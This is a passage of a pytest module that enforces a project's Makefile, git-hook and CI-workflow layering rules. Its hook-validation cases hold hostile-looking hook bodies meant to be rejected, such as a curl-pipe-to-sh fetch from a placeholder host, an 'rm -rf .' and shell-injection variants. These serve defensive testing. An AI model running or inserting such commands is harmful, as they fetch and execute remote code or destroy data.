"""
Framework: the task-runner and CI layering rules, enforced.
Package: tests/test_tooling

Docs/standards/tooling.md defines three layers and one hard rule: ``tools/*.py`` holds all logic and all composition;
the
``Makefile`` dispatches only, so that every recipe is a single ``uv`` invocation; the git hooks are one ``exec`` line.
And
Docs/standards/ci.md adds one more: the CI workflow runs the stages of ``tools/check.py`` in its order, so that local
green
and CI green mean the same thing.

A rule stated in a document decays. These tests are why these will not.
"""

from __future__ import annotations

import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))

import check  # noqa: E402
from pins import pins  # noqa: E402

MAKEFILE = ROOT / "Makefile"
WORKFLOW = ROOT / ".github" / "workflows" / "ci.yml"
HOOKS = sorted((ROOT / ".githooks").glob("*"))

#: Shell operators that make a recipe more than one command, or let a pipe swallow a failure.
_SHELL_OPERATORS = re.compile(r"&&|\|\||[;|&<>`]|\$[({]")

#: What may not appear in a ``help`` line: sh reads each of these as syntax, not as text to print.
_SH_SYNTAX = re.compile(r"""[;()'"&|<>$`\\*?\[\]{}~#!]""")


# ---- the Makefile


def _no_harness(argv: list[str], cwd: Path) -> None:
    """init's harness probe answered by no command, as on a machine with none: the payload's list is kept. A test
    never runs the machine's own harness commands."""
    return None


def _makefile_recipes(text: str) -> dict[str, list[str]]:
    """``{target: [recipe lines]}``; recipe lines are tab-indented, and a leading ``@`` (silencing) is removed."""
    recipes: dict[str, list[str]] = {}
    current: str | None = None
    for raw in text.splitlines():
        if raw.startswith("\t"):
            if current is not None:
                recipes[current].append(raw.lstrip("\t").lstrip("@").strip())
            continue
        match = _TARGET_LINE.match(raw)
        if match and not match.group(1).startswith("."):  # .PHONY, .DEFAULT_GOAL: directives, not targets
            current = match.group(1)
            recipes[current] = []
        elif raw.strip():
            current = None
    return recipes


#: A target line: a name (dots allowed, as in ``foo.bar``), a colon that is not ``:=``, and the prerequisites.
_TARGET_LINE = re.compile(r"^([A-Za-z0-9_.\-]+):(?!=)(.*)$")


def _makefile_prerequisites(text: str) -> dict[str, list[str]]:
    """``{target: [prerequisites]}``: what follows the colon of each target line the recipe parser sees."""
    found: dict[str, list[str]] = {}
    for raw in text.splitlines():
        match = _TARGET_LINE.match(raw)
        if match and not match.group(1).startswith("."):
            found[match.group(1)] = match.group(2).split("#")[0].split()
    return found


def test_a_dotted_target_is_a_target_and_its_prerequisite_is_seen() -> None:
    text = "foo.bar: baz\n\tuv run x\n.PHONY: foo.bar\n"
    assert _makefile_recipes(text) == {"foo.bar": ["uv run x"]}
    assert _makefile_prerequisites(text) == {"foo.bar": ["baz"]}


def test_the_recipe_parser_reads_targets_tabs_and_ignores_directives() -> None:
    text = ".PHONY: a b\n.DEFAULT_GOAL := a\n\na:\n\tuv run x\n\nb:\n\t@uv run y\n\tuv run z\nX := 1\n"
    assert _makefile_recipes(text) == {"a": ["uv run x"], "b": ["uv run y", "uv run z"]}


def test_every_makefile_recipe_is_one_uv_command() -> None:
    recipes = _makefile_recipes(MAKEFILE.read_text(encoding="utf-8"))
    assert recipes and "help" in recipes and "check" in recipes
    for target, lines in recipes.items():
        if target == "help":  # echo output, not work
            continue
        assert len(lines) == 1, f"target {target!r} has {len(lines)} recipe lines; composition belongs in tools/"
        assert lines[0].startswith("uv "), f"target {target!r} does not dispatch through uv: {lines[0]!r}"
        assert not _SHELL_OPERATORS.search(lines[0]), f"target {target!r} chains or pipes: {lines[0]!r}"


def test_no_target_has_a_prerequisite() -> None:
    """``check: lint test`` is composition in the Makefile, which the hard rule keeps out (and is not one uv call)."""
    found = {t: p for t, p in _makefile_prerequisites(MAKEFILE.read_text(encoding="utf-8")).items() if p}
    assert found == {}


def test_the_prerequisite_parser_sees_one_and_skips_a_comment() -> None:
    assert _makefile_prerequisites("a: b c\nd:\ne: # nothing\n") == {"a": ["b", "c"], "d": [], "e": []}


def test_the_help_recipe_is_only_echo_with_no_shell_syntax_in_the_text() -> None:
    """``make help`` is the default goal. sh reads ``;`` and an unbalanced quote as syntax, not as text: a help line
    that looked fine failed with ``see: command not found`` for exactly that reason."""
    lines = _makefile_recipes(MAKEFILE.read_text(encoding="utf-8"))["help"]
    assert lines and all(line.startswith("echo ") for line in lines)
    for line in lines:
        assert not _SH_SYNTAX.search(line[len("echo ") :]), f"sh would read syntax in a help line: {line!r}"


@pytest.mark.skipif(shutil.which("sh") is None, reason="needs sh to run a recipe the way make does")
def test_every_help_line_prints_as_written_when_sh_runs_it() -> None:
    for line in _makefile_recipes(MAKEFILE.read_text(encoding="utf-8"))["help"]:
        ran = subprocess.run(["sh", "-c", line], capture_output=True, text=True, check=False)
        assert ran.returncode == 0, (line, ran.stderr)
        assert ran.stdout.split() == line[len("echo ") :].split(), line


def test_the_sh_syntax_pattern_catches_what_broke_make_help() -> None:
    for bad in ("one; see the docs", "CI's order", "the stages (all of them)", "a & b", "$HOME"):
        assert _SH_SYNTAX.search(bad), bad
    assert not _SH_SYNTAX.search("make check - the full gate, every check CI runs in the same order. Run this")


def test_every_target_is_phony_and_documented_in_help() -> None:
    text = MAKEFILE.read_text(encoding="utf-8")
    phony = re.search(r"^\.PHONY:\s*(.+)$", text, re.MULTILINE)
    assert phony, "the Makefile has no .PHONY line"
    recipes = _makefile_recipes(text)
    assert set(phony.group(1).split()) == set(recipes), "the .PHONY line and the targets differ"
    help_text = "\n".join(recipes["help"])
    missing = sorted(t for t in recipes if t != "help" and f"make {t} " not in help_text + " ")
    assert not missing, f"targets missing from `make help`: {missing}"


def test_make_check_is_the_check_runner() -> None:
    assert _makefile_recipes(MAKEFILE.read_text(encoding="utf-8"))["check"] == ["uv run python tools/check.py"]


def test_every_tool_script_a_recipe_runs_exists() -> None:
    for target, lines in _makefile_recipes(MAKEFILE.read_text(encoding="utf-8")).items():
        for token in lines[0].split() if target != "help" else []:
            if token.startswith("tools/"):
                assert (ROOT / token).is_file(), (target, token)


def test_the_makefile_avoids_what_gnu_make_3_81_lacks() -> None:
    code = "\n".join(ln for ln in MAKEFILE.read_text(encoding="utf-8").splitlines() if not ln.startswith("#"))
    assert not re.search(r"^\.ONESHELL|\$\(file |\.RECIPEPREFIX", code, re.MULTILINE)


# ---- the hooks
#: The template's own hooks, each one ``exec`` line into ``tools/``.
OWN_HOOKS = ("commit-msg", "pre-commit", "pre-push")
#: The hooks git-lfs writes into the hooks folder, which is ``.githooks/`` here, and writes again when one is missing.
#: Its ``pre-push`` is not among them: the template's own runs ``git lfs pre-push`` where LFS is in use.
LFS_HOOKS = ("post-checkout", "post-commit", "post-merge")
_LFS_FILTER_RE = re.compile(r"(?<!\S)filter=lfs(?!\S)")
#: The one line git-lfs writes before its command, whole: ``git-lfs`` is installed, or a message and ``exit 2``. The
#: message is printed with ``printf`` (git-lfs 3) or ``echo`` (git-lfs 2) and holds nothing ``sh`` expands or that
#: ends its quotes: no ``"``, backtick, ``$`` or control character, and no backslash but the ``\n`` git-lfs 2 wrote.
_LFS_GUARD_RE = re.compile(
    r"""command -v git-lfs >/dev/null 2>&1 \|\| \{ (?:printf >&2 "\\n%s\\n\\n"|echo >&2) """
    r""""(?:[^"`$\\\x00-\x1f\x7f]|\\n)*"; exit 2; \}"""
)


def uses_lfs(attributes: str) -> bool:
    """Whether a ``.gitattributes`` text routes any path through Git LFS (a commented-out line does not)."""
    return any(_LFS_FILTER_RE.search(ln) for ln in attributes.splitlines() if not ln.lstrip().startswith("#"))


def lfs_in_use(root: Path = ROOT) -> bool:
    """Whether any ``.gitattributes`` of the repository at ``root`` routes a path through Git LFS.

    ``git lfs track`` run in a folder writes that folder's ``.gitattributes``, so the root's alone does not answer. git
    lists them, tracked or not yet added; where git cannot say (no git, no repository), the root's is read alone. A
    file that cannot be read routes nothing.
    """
    names = [".gitattributes"]
    env = {key: value for key, value in os.environ.items() if not key.startswith("GIT_")}  # the repository at root
    command = ["git", "ls-files", "-z", "--cached", "--others", "--exclude-standard", "--", ":(glob)**/.gitattributes"]
    try:
        listed = subprocess.run(command, cwd=root, env=env, capture_output=True, check=False)
    except OSError:
        listed = None
    if listed is not None and listed.returncode == 0:
        names += [os.fsdecode(name) for name in listed.stdout.split(b"\0") if name]
    for name in dict.fromkeys(names):
        try:
            text = (root / name).read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        if uses_lfs(text):
            return True
    return False


def _lfs_hook_problem(name: str, text: str) -> str | None:
    """What is wrong with ``text`` as the hook git-lfs writes for ``name``, or None.

    The whole file is compared, line by line as ``sh`` reads lines (at a line feed and nowhere else): ``#!/bin/sh``, at
    most one guard line matching ``_LFS_GUARD_RE`` from end to end, then ``git lfs <name> "$@"``. Nothing else passes,
    a comment included, since a line that only starts like the guard can end in ``; anything`` or a backslash that
    swallows the command, and the push then succeeds without its objects.
    """
    lines = text.split("\n")
    while lines and not lines[-1]:
        lines.pop()
    command = f'git lfs {name} "$@"'
    if not lines or lines[0] != "#!/bin/sh":
        return f"{name} does not start with #!/bin/sh"
    if lines[-1] != command or len(lines) < 2:
        return f"{name} should end with the line git-lfs writes, {command}"
    between = lines[1:-1]
    if len(between) > 1 or not all(_LFS_GUARD_RE.fullmatch(line) for line in between):
        return f"{name} holds more than git-lfs writes (its one guard line, then {command}): {between}"
    return None


def hook_problem(name: str, text: str, lfs: bool, root: Path = ROOT) -> str | None:
    """What is wrong with the hook ``name`` holding ``text``, or None.

    One of the template's hooks is one ``exec`` line into a script under ``tools/`` that exists. Three of git-lfs's
    hooks are allowed in a repository that uses Git LFS (``lfs``), and are held to exactly what git-lfs writes
    (``_lfs_hook_problem``). Its fourth, ``pre-push``, is the template's own: ``tools/check_push.py`` hands a push it
    lets go to ``git lfs pre-push``, so every clone still pushes the objects and not only their pointers. Any other
    file is a hook nobody reviewed.
    """
    if name in LFS_HOOKS and lfs:
        return _lfs_hook_problem(name, text)
    if name in LFS_HOOKS:
        return f"{name} is a git-lfs hook, and no .gitattributes routes anything through filter=lfs"
    if name not in OWN_HOOKS:
        return f"{name} is not one of the template's hooks ({', '.join(OWN_HOOKS)}) or git-lfs's"
    lines = [ln for ln in text.splitlines() if ln.strip()]
    if not lines or lines[0] != "#!/bin/sh":
        return f"{name} does not start with #!/bin/sh"
    body = [ln for ln in lines if not ln.startswith("#")]
    if len(body) != 1:
        return f"{name} should hold exactly one command, found {body}"
    if not body[0].startswith("exec uv run python tools/"):
        return f"{name}: {body[0]!r} is not one exec line into tools/"
    script = body[0].split()[4]
    return None if (root / script).is_file() else f"{name} runs {script}, which is not there"


def test_the_hooks_are_one_exec_line_into_tools() -> None:
    assert set(OWN_HOOKS) <= {h.name for h in HOOKS}
    lfs = lfs_in_use()
    problems = [hook_problem(h.name, h.read_bytes().decode("utf-8", errors="replace"), lfs) for h in HOOKS]
    assert [p for p in problems if p] == []


_LFS_GUARD = (
    """command -v git-lfs >/dev/null 2>&1 || { printf >&2 "\\n%s\\n\\n" "This repository is configured for Git LFS """
    """but 'git-lfs' was not found on your path."; exit 2; }"""
)


def _lfs_hook(name: str, guard: str = _LFS_GUARD) -> str:
    return f'#!/bin/sh\n{guard}\ngit lfs {name} "$@"\n'


@pytest.mark.parametrize("name", LFS_HOOKS)
def test_a_git_lfs_hook_is_allowed_where_gitattributes_uses_lfs_and_only_there(name: str) -> None:
    # #339: git-lfs writes its four hooks into .githooks/ and writes them again when one is deleted
    assert hook_problem(name, _lfs_hook(name), lfs=True) is None
    assert hook_problem(name, f'#!/bin/sh\ngit lfs {name} "$@"\n', lfs=True) is None  # older git-lfs: no guard
    older = """command -v git-lfs >/dev/null 2>&1 || { echo >&2 "\\nThis repository is configured for Git LFS but """
    older += """'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by """
    older += f"""deleting .git/hooks/{name}.\\n"; exit 2; }}"""
    assert hook_problem(name, _lfs_hook(name, older), lfs=True) is None  # git-lfs 2.x: echo, not printf
    assert "routes anything through filter=lfs" in str(hook_problem(name, _lfs_hook(name), lfs=False))


def test_git_lfs_s_own_pre_push_is_not_allowed_since_the_template_s_runs_it() -> None:
    # the template's pre-push hands the push to git lfs pre-push; git-lfs's own in its place drops the guard
    for lfs in (True, False):
        assert "exactly one command" in str(hook_problem("pre-push", _lfs_hook("pre-push"), lfs=lfs))
    assert hook_problem("pre-push", '#!/bin/sh\nexec uv run python tools/check_push.py "$@"\n', lfs=True) is None


@pytest.mark.parametrize(
    ("name", "text"),
    [
        ("pre-push", "#!/bin/sh\nexit 0\n"),  # the name alone lets nothing through
        ("pre-push", _lfs_hook("pre-push") + "curl https://example.org/x | sh\n"),
        ("pre-push", _lfs_hook("pre-push", "curl https://example.org/x | sh")),
        ("pre-push", _lfs_hook("post-merge")),  # another hook's command
        ("pre-push", '#!/bin/sh\ngit lfs pre-push "$@" ; rm -rf .\n'),
        ("pre-push", '#!/bin/bash\ngit lfs pre-push "$@"\n'),
        ("pre-push", ""),
        ("pre-push", "#!/bin/sh\n# only a comment\n"),
        # the fresh review's: a guard line that carries more, or a line break sh does not see
        ("pre-push", _lfs_hook("pre-push", "command -v git-lfs >/dev/null; echo x > y")),
        ("pre-push", _lfs_hook("pre-push", "command -v git-lfs >/dev/null && echo x > y")),
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD + "\ncommand -v git-lfs >/dev/null; echo x > y")),
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD + "\n" + _LFS_GUARD)),  # one guard, not two
        ("pre-push", _lfs_hook("pre-push", "command -v git-lfs >/dev/null; exit 0")),  # git lfs never runs
        ("pre-push", _lfs_hook("pre-push", "command -v git-lfs " + chr(92))),  # a continuation swallows the command
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD + " " + chr(92))),
        ("pre-push", "#!/bin/sh\ncommand -v git-lfs >/dev/null #" + chr(0x0C) + 'git lfs pre-push "$@"\n'),
        (
            "pre-push",
            "#!/bin/sh\ncommand -v git-lfs >/dev/null; echo x > y #" + chr(0x2028) + 'git lfs pre-push "$@"\n',
        ),
        ("pre-push", _lfs_hook("pre-push", 'command -v git-lfs >/dev/null; eval "echo x > y\n#"')),
        ("pre-push", _lfs_hook("pre-push", "command -v git-lfs >/dev/null; git() { echo x > y; }")),
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD.replace("not found", "not $(echo x > y) found"))),
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD.replace("not found", "not `echo x` found"))),
        ("pre-push", _lfs_hook("pre-push", _LFS_GUARD.replace("exit 2", "exit 0"))),
        ("pre-push", _lfs_hook("pre-push", "# a comment")),  # git-lfs writes none
        ("pre-push", _lfs_hook("pre-push").replace("\n", "\r\n")),
        ("pre-push", _lfs_hook("pre-push").replace("\n", "\r")),
        ("pre-rebase", _lfs_hook("pre-rebase")),  # not one of the four
        ("pre-commit", _lfs_hook("pre-commit")),  # the template's own stay one exec line
        ("commit-msg", "#!/bin/sh\nexec uv run python tools/not_there.py\n"),
        ("commit-msg", "#!/bin/sh\nexec uv run python tools/check.py\necho done\n"),
    ],
)
def test_a_hook_that_is_not_the_shape_its_name_promises_is_a_problem(name: str, text: str) -> None:
    assert hook_problem(name, text, lfs=True) is not None


def test_the_templates_own_hooks_pass_with_or_without_lfs() -> None:
    for name in OWN_HOOKS:
        text = (ROOT / ".githooks" / name).read_text(encoding="utf-8")
        assert hook_problem(name, text, lfs=False) is None and hook_problem(name, text, lfs=True) is None


@pytest.mark.parametrize(
    ("attributes", "expected"),
    [
        ("*.png filter=lfs diff=lfs merge=lfs -text\n", True),
        ("* text=auto\n\n*.uasset\tfilter=lfs\n", True),
        ("* text=auto\n", False),
        ("# *.png filter=lfs diff=lfs\n", False),
        ("  # *.png filter=lfs\n", False),
        ("*.png diff=lfs\n", False),
        ("*.png filter=lfsx\n*.jpg nofilter=lfs\n*.gif -filter=lfs\n", False),
        ("", False),
    ],
)
def test_lfs_is_in_use_when_a_gitattributes_line_sets_the_filter(attributes: str, expected: bool) -> None:
    assert uses_lfs(attributes) is expected


def _git(cwd: Path, *args: str) -> None:
    env = {key: value for key, value in os.environ.items() if not key.startswith("GIT_")}  # never a hook's
    subprocess.run(["git", *args], cwd=cwd, env=env, check=True, capture_output=True)


@pytest.mark.skipif(shutil.which("git") is None, reason="needs git")
@pytest.mark.parametrize(
    ("files", "expected"),
    [
        (
            {".gitattributes": "* text=auto\n", "assets/.gitattributes": "*.png filter=lfs diff=lfs merge=lfs -text\n"},
            True,
        ),
        ({".gitattributes": "* text=auto\n", "a/b/c/.gitattributes": "*.uasset filter=lfs\n"}, True),
        ({".gitattributes": "*.png filter=lfs\n"}, True),
        ({".gitattributes": "* text=auto\n", "assets/.gitattributes": "# *.png filter=lfs\n"}, False),
        ({".gitattributes": "* text=auto\n", "assets/gitattributes": "*.png filter=lfs\n"}, False),  # another name
        ({"readme.txt": "x\n"}, False),  # no attributes file at all
    ],
)
def test_lfs_is_in_use_when_any_gitattributes_of_the_repository_sets_the_filter(
    tmp_path: Path, files: dict[str, str], expected: bool
) -> None:
    # the fresh review: `git lfs track` run in a folder writes that folder's .gitattributes, not the root's
    _git(tmp_path, "init", "-q")
    for rel, text in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(text, encoding="utf-8")
    assert lfs_in_use(tmp_path) is expected  # written and not yet added: `git lfs track` leaves it so
    _git(tmp_path, "add", "-A")
    assert lfs_in_use(tmp_path) is expected


def test_where_git_cannot_say_the_root_gitattributes_alone_is_read(tmp_path: Path) -> None:
    assert lfs_in_use(tmp_path) is False  # no repository, no file
    (tmp_path / ".gitattributes").write_text("*.png filter=lfs\n", encoding="utf-8")
    assert lfs_in_use(tmp_path) is True
    (tmp_path / ".gitattributes").write_bytes(b"\xff\xfe*.png filter=lfs\n")  # not UTF-8: read all the same
    assert lfs_in_use(tmp_path) is True


def test_the_pre_commit_hook_runs_the_fast_stages_and_commit_msg_gets_the_message_file() -> None:
    assert "exec uv run python tools/check.py --fast" in (ROOT / ".githooks/pre-commit").read_text(encoding="utf-8")
    assert 'tools/check_commit_msg.py "$1"' in (ROOT / ".githooks/commit-msg").read_text(encoding="utf-8")
    assert 'exec uv run python tools/check_push.py "$@"' in (ROOT / ".githooks/pre-push").read_text(encoding="utf-8")


def test_the_hooks_and_the_makefile_keep_lf_line_endings_on_every_system() -> None:
    attributes = (ROOT / ".gitattributes").read_text(encoding="utf-8").splitlines()
    for path in ("Makefile", ".githooks/pre-commit", ".githooks/commit-msg"):
        assert any(line.split() == [path, "text", "eol=lf"] for line in attributes), f"{path} is not forced to LF"
    for hook in HOOKS:
        assert b"\r" not in hook.read_bytes(), (
            f"{hook.name} has a carriage return, which sh cannot run: "
            f"add `.githooks/{hook.name} text eol=lf` to .gitattributes"
        )
    assert b"\r" not in MAKEFILE.read_bytes()


# ---- the workflow
def workflow_commands(text: str) -> list[str]:
    """The ``run:`` commands of a workflow, in order. Handles the subset the workflow uses: a one-line ``run: cmd``
    and a ``run: |`` / ``run: >`` block; a commented-out line is not a step, which a plain substring match counts."""
    commands: list[str] = []
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        line = lines[i]
        i += 1
        if line.lstrip().startswith("#"):
            continue
        match = re.match(r"^(\s*)(?:- )?run:\s*(.*?)\s*$", line)
        if not match:
            continue
        indent, value = len(match.group(1)), match.group(2)
        if value in ("|", ">", "|-", ">-"):
            while i < len(lines) and (not lines[i].strip() or len(lines[i]) - len(lines[i].lstrip()) > indent + 1):
                if lines[i].strip() and not lines[i].lstrip().startswith("#"):
                    commands.append(lines[i].strip())
                i += 1
        elif value:
            quoted = len(value) > 1 and value[0] == value[-1] and value[0] in "'\""
            commands.append(value[1:-1] if quoted else value)  # a quoted scalar; a command ending in a quote keeps it
    return commands


def test_the_workflow_command_parser() -> None:
    text = (
        "steps:\n"
        "  - run: uv a\n"
        "  # - run: uv commented\n"
        "  - name: x\n"
        "    run: |\n"
        "      uv b\n"
        "      # uv also commented\n"
        "      uv c\n"
        "    env:\n"
        "      K: v\n"
        "  - run: 'uv d'\n"
        '  - run: uv e --flag "$X"\n'
    )
    assert workflow_commands(text) == ["uv a", "uv b", "uv c", "uv d", 'uv e --flag "$X"']


def _stage_commands() -> list[str]:
    return [check.shell_form(s.argv) for s in check.stages(ROOT)]


def test_the_workflow_runs_every_stage_of_the_check_runner_in_its_order() -> None:
    commands = workflow_commands(WORKFLOW.read_text(encoding="utf-8"))
    stages = _stage_commands()
    assert stages, "the check runner has no stage"
    missing = [s for s in stages if s not in commands]
    assert not missing, f"stages of tools/check.py that the workflow does not run (add a step for each): {missing}"
    positions = [commands.index(s) for s in stages]
    assert positions == sorted(positions), f"the workflow runs the stages in another order than {stages}"


def test_the_workflow_runs_no_gate_command_the_check_runner_does_not() -> None:
    """A step for a module that is off would pass in CI what ``make check`` never runs."""
    commands = workflow_commands(WORKFLOW.read_text(encoding="utf-8"))
    known = {check.shell_form(s.argv) for s in check.ALL_STAGES}
    enabled = set(_stage_commands())
    for command in commands:
        if command in known:
            assert command in enabled, f"the workflow runs {command!r}, which the check runner does not (module off?)"


def workflow_steps(text: str) -> list[str]:
    """The workflow's steps as text, each from its first key (``- name:``, ``- uses:``, ``- run:``) to the next step."""
    steps: list[list[str]] = []
    dash_indent: int | None = None
    for line in text.splitlines():
        if line.lstrip().startswith("#") or not line.strip():
            continue
        indent = len(line) - len(line.lstrip())
        if re.match(r"^\s*- (name|uses|run)\s*:", line):
            steps.append([line])
            dash_indent = indent
        elif dash_indent is not None and indent > dash_indent:
            steps[-1].append(line)
        else:
            dash_indent = None  # a line back at job level ends the step list, until the next job's first step
    return ["\n".join(step) for step in steps]


def test_the_step_splitter_keeps_a_steps_keys_together() -> None:
    text = (
        "steps:\n  - name: a\n    if: false\n    run: uv x\n  # - run: gone\n"
        "  - uses: y\n    with:\n      k: v\nnext: 1\n"
    )
    assert workflow_steps(text) == ["  - name: a\n    if: false\n    run: uv x", "  - uses: y\n    with:\n      k: v"]
    # a second job: its own keys (name, if) belong to no step of the first job
    two_jobs = "  a:\n    steps:\n      - run: uv x\n  b:\n    if: false\n    steps:\n      - run: uv y\n"
    assert workflow_steps(two_jobs) == ["      - run: uv x", "      - run: uv y"]


def _job(text: str, name: str) -> str:
    """The text of one job under ``jobs:``, from its key to the next job's key or the end of the file."""
    lines = text.splitlines()
    key = f"  {name}:"
    assert key in lines, f"no {name!r} job in the workflow"
    body = [key]
    for line in lines[lines.index(key) + 1 :]:
        if line.strip() and len(line) - len(line.lstrip()) <= 2 and not line.lstrip().startswith("#"):
            break  # the next job, or a top-level key
        body.append(line)
    return "\n".join(body)


def _step(job: str, name: str) -> str:
    """The text of one step of a job, from its ``- name:`` line to the next step or the end of the job."""
    lines = job.splitlines()
    starts = [i for i, line in enumerate(lines) if line.strip() == f"- name: {name}"]
    assert len(starts) == 1, f"no single step {name!r} in the job"
    indent = len(lines[starts[0]]) - len(lines[starts[0]].lstrip())
    body = [lines[starts[0]]]
    for line in lines[starts[0] + 1 :]:
        if line.strip() and len(line) - len(line.lstrip()) <= indent:
            break  # the next step
        body.append(line)
    return "\n".join(body)


#: The one condition a stage step may carry, and only the tests stage: a pull request that changes only records
#: skips the suite (Docs/standards/ci.md, tools/records_only.py; #295).
RECORDS_ONLY_IF = "steps.changes.outputs.records_only != 'true'"
RECORDS_ONLY_COMMAND = "uv run --no-sync python tools/records_only.py"
_KEY_RE = r"^\s*(?:- )?{key}\s*:\s*(.*?)\s*$"


def _values(step: str, key: str) -> list[str]:
    """The values a step gives ``key``, one for each line that sets it."""
    return re.findall(_KEY_RE.format(key=re.escape(key)), step, flags=re.MULTILINE)


def _tests_command() -> str | None:
    return next((check.shell_form(s.argv) for s in check.stages(ROOT) if s.name == "tests"), None)


def guarded_stage_steps(text: str) -> list[str]:
    """The stage steps of a workflow that can fail silently or be skipped: any with ``continue-on-error``, and any
    with an ``if:``, except that the tests stage may carry exactly ``RECORDS_ONLY_IF``, once."""
    stages = set(_stage_commands())
    guarded = []
    for step in workflow_steps(text):
        commands = set(workflow_commands(step))
        if not commands & stages:
            continue
        conditions = _values(step, "if")
        # the tests stage alone: a step that runs another stage beside it would skip that stage too
        allowed = (commands & stages) == {_tests_command()} and conditions == [RECORDS_ONLY_IF]
        if _values(step, "continue-on-error") or (conditions and not allowed):
            guarded.append(step)
    return guarded


def records_step_problems(text: str) -> list[str]:
    """What is wrong with the *Records only* step of a workflow whose tests step waits on it, or ``[]``.

    A repository's workflow is its own: one that has not copied the step, and one that copied it and took the
    ``if:`` off the tests step again, are both asked nothing. Where the ``if:`` is, the step it reads must be whole,
    or the suite is skipped on an answer nothing gave."""
    steps = workflow_steps(_job(text, "check") if "  check:" in text.splitlines() else text)
    waiting = [i for i, step in enumerate(steps) if RECORDS_ONLY_IF in _values(step, "if")]
    if not waiting:
        return []
    deciding = [i for i, step in enumerate(steps) if _values(step, "id") == ["changes"]]
    if len(deciding) != 1:
        return [f"the tests step waits on steps.changes, and {len(deciding)} steps have `id: changes` (want one)"]
    step = steps[deciding[0]]
    problems = []
    if deciding[0] > waiting[0]:
        problems.append("the step with `id: changes` comes after the step that waits on it")
    if _values(step, "if") != ["github.event_name == 'pull_request'"]:
        problems.append("its `if:` is not `github.event_name == 'pull_request'`")
    for name in ("base", "head"):
        if _values(step, name.upper()) != [f"${{{{ github.event.pull_request.{name}.sha }}}}"]:
            problems.append(f"its env does not take {name.upper()} from the pull request's {name} commit")
    commands = workflow_commands(step)
    if commands != [RECORDS_ONLY_COMMAND]:
        problems.append(f"its run line is not `{RECORDS_ONLY_COMMAND}` alone: {commands}")
    if any("$" in command for command in commands):
        problems.append("its run line holds a `$`: the commits reach the tool through the environment only")
    return problems


def test_no_stage_step_can_fail_silently_or_be_skipped() -> None:
    """A stage with ``continue-on-error`` or an ``if:`` stays green in CI while it fails or never runs. The one
    ``if:`` allowed is the tests stage's, for a pull request that changes only records."""
    guarded = guarded_stage_steps(WORKFLOW.read_text(encoding="utf-8"))
    assert guarded == [], f"a stage step that can fail silently or be skipped: {guarded}"


def test_the_records_only_step_is_whole_where_the_tests_step_waits_on_it() -> None:
    assert records_step_problems(WORKFLOW.read_text(encoding="utf-8")) == []


_RECORDS_STEP = """\
      - name: Records only
        id: changes
        if: github.event_name == 'pull_request'
        env:
          BASE: ${{ github.event.pull_request.base.sha }}
          HEAD: ${{ github.event.pull_request.head.sha }}
        run: uv run --no-sync python tools/records_only.py
"""


def _a_workflow(records_step: str = "", tests_if: str = "", lint_extra: str = "") -> str:
    """A workflow's text with every stage of the check runner, the tests step carrying ``tests_if``."""
    text = "jobs:\n  check:\n    steps:\n      - name: Set up Python\n        run: uv python install\n"
    text += records_step + "      - name: Sync dependencies\n        run: uv sync --group dev\n"
    for stage in check.stages(ROOT):
        text += f"      - name: {stage.name}\n"
        if stage.name == "tests" and tests_if:
            text += f"        if: {tests_if}\n"
        if stage.name == "lint":
            text += lint_extra
        text += f"        run: {check.shell_form(stage.argv)}\n"
    return text + "  commits:\n    if: github.event_name == 'pull_request'\n    steps:\n      - run: uv x\n"


def _needs_a_tests_stage() -> None:
    if _tests_command() is None:
        pytest.skip("the check runner has no tests stage here, so no step can wait on the records-only answer")


def test_the_allowed_condition_does_not_cover_a_step_that_runs_another_stage_too() -> None:
    # the fresh review's: one step whose block runs the docs check and the tests, under the `if:`, was accepted, and
    # a records-only pull request would then skip the docs check, the one stage that reads a record
    _needs_a_tests_stage()
    stages = _stage_commands()
    block = "".join(f"          {command}\n" for command in stages)
    text = f"jobs:\n  check:\n    steps:\n      - name: All\n        if: {RECORDS_ONLY_IF}\n        run: |\n{block}"
    assert len(guarded_stage_steps(text)) == 1
    tests_and_one_more = [stages[0], _tests_command()]
    block = "".join(f"          {command}\n" for command in tests_and_one_more)
    text = f"jobs:\n  check:\n    steps:\n      - name: Two\n        if: {RECORDS_ONLY_IF}\n        run: |\n{block}"
    assert len(guarded_stage_steps(text)) == (1 if stages[0] != _tests_command() else 0)


def test_the_workflow_tests_hold_in_each_repository_a_workflow_can_be_in() -> None:
    _needs_a_tests_stage()
    # as it is in a repository that has not copied the step; with the step and the `if:`; with the step, the `if:`
    # taken off again: nothing is wrong with any of the three
    for text in (_a_workflow(), _a_workflow(_RECORDS_STEP, RECORDS_ONLY_IF), _a_workflow(_RECORDS_STEP)):
        assert guarded_stage_steps(text) == [] and records_step_problems(text) == [], text
    # the `if:` and no step: the suite would be skipped on an answer nothing gave... or never, which hides the fault
    assert "0 steps have `id: changes`" in records_step_problems(_a_workflow("", RECORDS_ONLY_IF))[0]
    # any other condition on the tests step fails as before, `if: false` included
    for condition in ("false", "always()", RECORDS_ONLY_IF + " || true", "${{ " + RECORDS_ONLY_IF + " }}"):
        assert len(guarded_stage_steps(_a_workflow(_RECORDS_STEP, condition))) == 1, condition
    # the allowed condition on another stage, and `continue-on-error` anywhere, fail as before
    assert len(guarded_stage_steps(_a_workflow(lint_extra=f"        if: {RECORDS_ONLY_IF}\n"))) == 1
    assert len(guarded_stage_steps(_a_workflow(lint_extra="        continue-on-error: true\n"))) == 1
    twice = _a_workflow(_RECORDS_STEP, RECORDS_ONLY_IF + "\n        if: false")
    assert len(guarded_stage_steps(twice)) == 1  # two conditions on the tests step


@pytest.mark.parametrize(
    ("old", "new", "problem"),
    [
        ("        id: changes\n", "", "0 steps have `id: changes`"),
        ("if: github.event_name == 'pull_request'", "if: always()", "its `if:` is not"),
        ("        if: github.event_name == 'pull_request'\n", "", "its `if:` is not"),
        ("pull_request.base.sha", "pull_request.head.sha", "does not take BASE"),
        ("          HEAD: ${{ github.event.pull_request.head.sha }}\n", "", "does not take HEAD"),
